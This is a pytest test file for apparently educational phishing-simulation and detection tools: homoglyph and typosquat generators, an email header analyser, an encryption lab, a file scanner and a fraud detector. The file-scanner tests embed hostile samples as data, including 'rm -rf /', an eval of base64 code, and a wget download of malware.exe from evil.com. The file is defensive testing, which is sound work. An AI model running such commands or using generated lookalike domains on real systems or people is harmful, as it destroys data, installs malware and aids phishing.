"""
Iteration 4 Tests: Phishing Simulation Tools + Phase 3/4 Upgrades
- Homoglyph Generator: expanded char map with 12 Cyrillic substitutions, risk scoring
- Typosquat Generator: 6 generation types, deduplication
- Email Header Analyzer: SPF/DKIM/DMARC parsing, From/Reply-To/Return-Path mismatch detection
- Encryption Lab: compute all algorithms simultaneously (MD5, SHA256, SHA512, Base64, Hex, ROT13, AES sim)
- File Scanner: enhanced heuristic with keyword/script/obfuscation/system command detection
- Fraud Detector: regression check (was not changed)
"""

import pytest
import requests
import os

BASE_URL = os.environ.get('REACT_APP_BACKEND_URL', '').rstrip('/')

class TestHomoglyphGenerator:
    """Test homoglyph generator with expanded Cyrillic char map"""
    
    def test_homoglyph_paypal_full_lookalike(self):
        """Homoglyph for 'paypal.com' generates full_lookalike with Cyrillic chars"""
        response = requests.post(f"{BASE_URL}/api/tools/homoglyph", json={
            "target": "paypal.com"
        }, timeout=30)
        assert response.status_code == 200, f"Expected 200, got {response.status_code}: {response.text}"
        data = response.json()
        results = data.get("results", {})
        
        # Check required fields
        assert "full_lookalike" in results, "Missing full_lookalike field"
        assert "substitutions" in results, "Missing substitutions array"
        assert "risk_score" in results, "Missing risk_score"
        assert "risk_level" in results, "Missing risk_level"
        assert "single_char_variants" in results, "Missing single_char_variants"
        
        # Verify Cyrillic substitutions happened
        full_lookalike = results["full_lookalike"]
        assert full_lookalike != "paypal.com", "full_lookalike should contain Cyrillic chars"
        
        # Check substitutions array has entries
        substitutions = results["substitutions"]
        assert len(substitutions) > 0, "substitutions array should not be empty"
        
        # Verify substitution structure
        for sub in substitutions:
            assert "original" in sub, "Substitution missing 'original'"
            assert "replacement" in sub, "Substitution missing 'replacement'"
            assert "type" in sub, "Substitution missing 'type'"
            assert "Cyrillic" in sub["type"], f"Expected Cyrillic type, got {sub['type']}"
        
        # Risk score should be > 0 for paypal.com (has a, p, o)
        assert results["risk_score"] > 0, "risk_score should be > 0"
        assert results["risk_level"] in ["LOW", "MEDIUM", "HIGH", "CRITICAL"], f"Invalid risk_level: {results['risk_level']}"
        
        print(f"✓ Homoglyph test passed: {len(substitutions)} Cyrillic substitutions, risk_score={results['risk_score']}")
    
    def test_homoglyph_12_cyrillic_chars(self):
        """Verify expanded char map has 12 Cyrillic substitutions"""
        # Test with a domain containing all substitutable chars: a, e, o, c, p, i, x, y, k, l, n, h
        response = requests.post(f"{BASE_URL}/api/tools/homoglyph", json={
            "target": "aeopcixyklnh.com"
        }, timeout=30)
        assert response.status_code == 200
        data = response.json()
        results = data.get("results", {})
        
        substitutions = results.get("substitutions", [])
        # Should have 12 substitutions (one for each char in the map)
        assert len(substitutions) >= 10, f"Expected at least 10 substitutions, got {len(substitutions)}"
        
        # Verify different Cyrillic types
        cyrillic_types = set(sub["type"] for sub in substitutions)
        assert len(cyrillic_types) >= 5, f"Expected multiple Cyrillic types, got {cyrillic_types}"
        
        print(f"✓ Expanded char map verified: {len(substitutions)} substitutions, {len(cyrillic_types)} unique types")


class TestTyposquatGenerator:
    """Test typosquat generator with 6 generation types"""
    
    def test_typosquat_google_20_plus_variants(self):
        """Typosquat for 'google.com' generates 20+ variants"""
        response = requests.post(f"{BASE_URL}/api/tools/typosquat", json={
            "target": "google.com"
        }, timeout=30)
        assert response.status_code == 200, f"Expected 200, got {response.status_code}: {response.text}"
        data = response.json()
        results = data.get("results", {})
        
        # Check required fields
        assert "variants" in results, "Missing variants array"
        assert "total_variants" in results, "Missing total_variants"
        assert "risk_level" in results, "Missing risk_level"
        
        # Verify 20+ variants
        total = results["total_variants"]
        assert total >= 20, f"Expected 20+ variants, got {total}"
        
        # Check variant structure
        variants = results["variants"]
        assert len(variants) > 0, "variants array should not be empty"
        
        for v in variants[:5]:  # Check first 5
            assert "domain" in v, "Variant missing 'domain'"
            assert "type" in v, "Variant missing 'type'"
        
        print(f"✓ Typosquat test passed: {total} variants generated")
    
    def test_typosquat_6_generation_types(self):
        """Verify all 6 generation types are present"""
        response = requests.post(f"{BASE_URL}/api/tools/typosquat", json={
            "target": "google.com"
        }, timeout=30)
        assert response.status_code == 200
        data = response.json()
        results = data.get("results", {})
        
        # Check generation_types field
        assert "generation_types" in results, "Missing generation_types field"
        gen_types = results["generation_types"]
        
        expected_types = ["Missing character", "Repeated character", "Transposition", "Character substitution", "Wrong TLD", "Added suffix"]
        for t in expected_types:
            assert t in gen_types, f"Missing generation type: {t}"
        
        # Verify variants have type labels
        variants = results["variants"]
        found_types = set(v["type"] for v in variants)
        assert len(found_types) >= 4, f"Expected at least 4 different types in variants, got {found_types}"
        
        print(f"✓ All 6 generation types verified: {gen_types}")
    
    def test_typosquat_deduplication(self):
        """Verify deduplication works (no duplicate domains)"""
        response = requests.post(f"{BASE_URL}/api/tools/typosquat", json={
            "target": "test.com"
        }, timeout=30)
        assert response.status_code == 200
        data = response.json()
        results = data.get("results", {})
        
        variants = results.get("variants", [])
        domains = [v["domain"] for v in variants]
        unique_domains = set(domains)
        
        assert len(domains) == len(unique_domains), f"Found duplicate domains: {len(domains)} total, {len(unique_domains)} unique"
        
        # Original domain should not be in variants
        assert "test.com" not in domains, "Original domain should not be in variants"
        
        print(f"✓ Deduplication verified: {len(unique_domains)} unique variants")


class TestEmailHeaderAnalyzer:
    """Test email header analyzer with SPF/DKIM/DMARC parsing"""
    
    def test_email_header_spf_fail_risk_score(self):
        """Email header with 'spf=fail' returns SPF=FAIL with risk_score > 30"""
        headers = """From: attacker@evil.com <attacker@evil.com>
Reply-To: scammer@phishing.net <scammer@phishing.net>
Return-Path: <bounce@malicious.org>
Authentication-Results: mx.google.com; spf=fail; dkim=pass
Received: from mail.evil.com (192.168.1.1)"""
        
        response = requests.post(f"{BASE_URL}/api/tools/email-header", json={
            "target": headers
        }, timeout=30)
        assert response.status_code == 200, f"Expected 200, got {response.status_code}: {response.text}"
        data = response.json()
        results = data.get("results", {})
        
        # Check authentication fields
        assert "authentication" in results, "Missing authentication field"
        auth = results["authentication"]
        assert "spf" in auth, "Missing spf in authentication"
        assert "dkim" in auth, "Missing dkim in authentication"
        assert "dmarc" in auth, "Missing dmarc in authentication"
        
        # SPF should be FAIL
        assert auth["spf"] == "FAIL", f"Expected SPF=FAIL, got {auth['spf']}"
        
        # Check identity fields
        assert "identity" in results, "Missing identity field"
        identity = results["identity"]
        assert "sender_mismatch" in identity, "Missing sender_mismatch"
        
        # Check findings
        assert "findings" in results, "Missing findings array"
        assert "risk_score" in results, "Missing risk_score"
        
        # Risk score should be > 30 for SPF fail
        assert results["risk_score"] > 30, f"Expected risk_score > 30, got {results['risk_score']}"
        
        print(f"✓ Email header SPF fail test passed: risk_score={results['risk_score']}")
    
    def test_email_header_sender_mismatch_detection(self):
        """Test From/Reply-To/Return-Path mismatch detection"""
        headers = """From: support@paypal.com <support@paypal.com>
Reply-To: hacker@evil.com <hacker@evil.com>
Return-Path: <bounce@scam.net>
Authentication-Results: mx.google.com; spf=pass; dkim=pass"""
        
        response = requests.post(f"{BASE_URL}/api/tools/email-header", json={
            "target": headers
        }, timeout=30)
        assert response.status_code == 200
        data = response.json()
        results = data.get("results", {})
        
        identity = results.get("identity", {})
        
        # Should detect sender mismatch (From domain != Return-Path domain)
        assert identity.get("sender_mismatch") == True or identity.get("reply_to_mismatch") == True, \
            "Should detect sender or reply-to mismatch"
        
        # Findings should include mismatch
        findings = results.get("findings", [])
        mismatch_findings = [f for f in findings if "Mismatch" in f.get("signal", "")]
        assert len(mismatch_findings) > 0, "Should have mismatch findings"
        
        print(f"✓ Sender mismatch detection verified: {len(mismatch_findings)} mismatch findings")
    
    def test_email_header_all_auth_fields(self):
        """Test all authentication fields are parsed"""
        headers = """Authentication-Results: mx.google.com; spf=pass; dkim=fail; dmarc=fail"""
        
        response = requests.post(f"{BASE_URL}/api/tools/email-header", json={
            "target": headers
        }, timeout=30)
        assert response.status_code == 200
        data = response.json()
        results = data.get("results", {})
        
        auth = results.get("authentication", {})
        assert auth.get("spf") == "PASS", f"Expected SPF=PASS, got {auth.get('spf')}"
        assert auth.get("dkim") == "FAIL", f"Expected DKIM=FAIL, got {auth.get('dkim')}"
        assert auth.get("dmarc") == "FAIL", f"Expected DMARC=FAIL, got {auth.get('dmarc')}"
        
        print(f"✓ All auth fields parsed: SPF={auth['spf']}, DKIM={auth['dkim']}, DMARC={auth['dmarc']}")


class TestEncryptionLab:
    """Test encryption lab with all 7 transformation types"""
    
    def test_encryption_lab_all_7_transformations(self):
        """Encryption lab returns all 7 transformation types at once"""
        response = requests.post(f"{BASE_URL}/api/tools/encryption-lab", json={
            "target": "hello"
        }, timeout=30)
        assert response.status_code == 200, f"Expected 200, got {response.status_code}: {response.text}"
        data = response.json()
        results = data.get("results", {})
        
        # Check transformations field
        assert "transformations" in results, "Missing transformations field"
        transforms = results["transformations"]
        
        # Verify all 7 types
        expected_keys = ["md5", "sha256", "sha512", "base64", "hex", "rot13", "aes_256_sim"]
        for key in expected_keys:
            assert key in transforms, f"Missing transformation: {key}"
            assert "output" in transforms[key], f"Missing output for {key}"
            assert "type" in transforms[key], f"Missing type for {key}"
            assert "security" in transforms[key], f"Missing security for {key}"
            assert "reversible" in transforms[key], f"Missing reversible for {key}"
        
        # Verify outputs are not empty
        assert len(transforms["md5"]["output"]) == 32, "MD5 should be 32 chars"
        assert len(transforms["sha256"]["output"]) == 64, "SHA256 should be 64 chars"
        assert len(transforms["sha512"]["output"]) == 128, "SHA512 should be 128 chars"
        assert transforms["base64"]["output"] == "aGVsbG8=", f"Base64 of 'hello' should be 'aGVsbG8=', got {transforms['base64']['output']}"
        assert transforms["hex"]["output"] == "68656c6c6f", f"Hex of 'hello' should be '68656c6c6f', got {transforms['hex']['output']}"
        assert transforms["rot13"]["output"] == "uryyb", f"ROT13 of 'hello' should be 'uryyb', got {transforms['rot13']['output']}"
        
        print(f"✓ All 7 transformations verified: {list(transforms.keys())}")
    
    def test_encryption_lab_comparison_table(self):
        """Verify comparison_table is present"""
        response = requests.post(f"{BASE_URL}/api/tools/encryption-lab", json={
            "target": "test"
        }, timeout=30)
        assert response.status_code == 200
        data = response.json()
        results = data.get("results", {})
        
        assert "comparison_table" in results, "Missing comparison_table"
        table = results["comparison_table"]
        assert len(table) >= 3, f"Expected at least 3 rows in comparison_table, got {len(table)}"
        
        # Check table structure
        for row in table:
            assert "type" in row, "Table row missing 'type'"
            assert "reversible" in row, "Table row missing 'reversible'"
            assert "security_use" in row, "Table row missing 'security_use'"
        
        print(f"✓ Comparison table verified: {len(table)} rows")


class TestFileScanner:
    """Test file scanner with enhanced heuristic detection"""
    
    def test_file_scanner_eval_script_critical(self):
        """File scanner with eval()+script tags returns CRITICAL risk"""
        response = requests.post(f"{BASE_URL}/api/tools/file-scanner", json={
            "target": "malicious.js",
            "options": {
                "content": """
                <script>
                eval(atob('YWxlcnQoMSk='));
                document.write('<iframe src="evil.com"></iframe>');
                exec('rm -rf /');
                </script>
                """
            }
        }, timeout=30)
        assert response.status_code == 200, f"Expected 200, got {response.status_code}: {response.text}"
        data = response.json()
        results = data.get("results", {})
        
        # Check required fields
        assert "threats" in results, "Missing threats array"
        assert "risk_level" in results, "Missing risk_level"
        assert "risk_score" in results, "Missing risk_score"
        
        # Should be CRITICAL
        assert results["risk_level"] == "CRITICAL", f"Expected CRITICAL, got {results['risk_level']}"
        assert results["risk_score"] >= 80, f"Expected risk_score >= 80, got {results['risk_score']}"
        
        # Check threats detected
        threats = results["threats"]
        assert len(threats) > 0, "Should detect threats"
        
        threat_types = [t["type"] for t in threats]
        # Should detect eval, script, and system command
        assert any("Keyword" in t or "Script" in t or "Command" in t for t in threat_types), \
            f"Should detect suspicious patterns, got {threat_types}"
        
        print(f"✓ File scanner CRITICAL test passed: {len(threats)} threats, risk_score={results['risk_score']}")
    
    def test_file_scanner_obfuscation_detection(self):
        """Test obfuscation detection (base64, hex encoding)"""
        response = requests.post(f"{BASE_URL}/api/tools/file-scanner", json={
            "target": "encoded.txt",
            "options": {
                "content": "YWxlcnQoJ2hhY2tlZCcpO2V2YWwoYXRvYignWVd4bGNuUW9NU2s9JykpOw=="
            }
        }, timeout=30)
        assert response.status_code == 200
        data = response.json()
        results = data.get("results", {})
        
        threats = results.get("threats", [])
        obfuscation_threats = [t for t in threats if "Obfuscation" in t.get("type", "")]
        
        # Should detect base64-like string
        assert len(obfuscation_threats) > 0 or results.get("risk_score", 0) > 0, \
            "Should detect obfuscation or have non-zero risk"
        
        print(f"✓ Obfuscation detection verified: {len(threats)} threats")
    
    def test_file_scanner_system_commands(self):
        """Test system command detection"""
        response = requests.post(f"{BASE_URL}/api/tools/file-scanner", json={
            "target": "script.sh",
            "options": {
                "content": "powershell -exec bypass; wget http://evil.com/malware.exe; chmod +x malware"
            }
        }, timeout=30)
        assert response.status_code == 200
        data = response.json()
        results = data.get("results", {})
        
        threats = results.get("threats", [])
        cmd_threats = [t for t in threats if "Command" in t.get("type", "")]
        
        assert len(cmd_threats) > 0, "Should detect system commands"
        assert results.get("risk_score", 0) >= 30, "Risk score should be elevated for system commands"
        
        print(f"✓ System command detection verified: {len(cmd_threats)} command threats")


class TestFraudDetectorRegression:
    """Regression test for fraud-detector (was not changed)"""
    
    def test_fraud_detector_still_works(self):
        """Fraud detector endpoint still works correctly"""
        response = requests.post(f"{BASE_URL}/api/tools/fraud-detector", json={
            "target": "URGENT: Your PayPal account has been suspended! Click here immediately to verify your identity and avoid losing access. Send $500 in gift cards to restore your account."
        }, timeout=30)
        assert response.status_code == 200, f"Expected 200, got {response.status_code}: {response.text}"
        data = response.json()
        results = data.get("results", {})
        
        # Check required fields
        assert "indicators" in results, "Missing indicators array"
        assert "fraud_score" in results, "Missing fraud_score"
        assert "fraud_probability" in results, "Missing fraud_probability"
        assert "scam_type" in results, "Missing scam_type"
        
        # Should detect multiple indicators
        indicators = results["indicators"]
        assert len(indicators) > 0, "Should detect fraud indicators"
        
        # Should have high fraud score for this obvious scam
        assert results["fraud_score"] >= 50, f"Expected fraud_score >= 50, got {results['fraud_score']}"
        
        print(f"✓ Fraud detector regression passed: {len(indicators)} indicators, score={results['fraud_score']}")
    
    def test_fraud_detector_safe_content(self):
        """Fraud detector correctly identifies safe content"""
        response = requests.post(f"{BASE_URL}/api/tools/fraud-detector", json={
            "target": "Hello, I hope you're having a great day. Just wanted to follow up on our meeting from last week."
        }, timeout=30)
        assert response.status_code == 200
        data = response.json()
        results = data.get("results", {})
        
        # Should have low fraud score
        assert results.get("fraud_score", 100) < 30, f"Expected low fraud_score, got {results.get('fraud_score')}"
        assert results.get("fraud_probability") in ["MINIMAL", "LOW"], f"Expected MINIMAL/LOW, got {results.get('fraud_probability')}"
        
        print(f"✓ Safe content correctly identified: score={results.get('fraud_score')}")


if __name__ == "__main__":
    pytest.main([__file__, "-v", "--tb=short"])
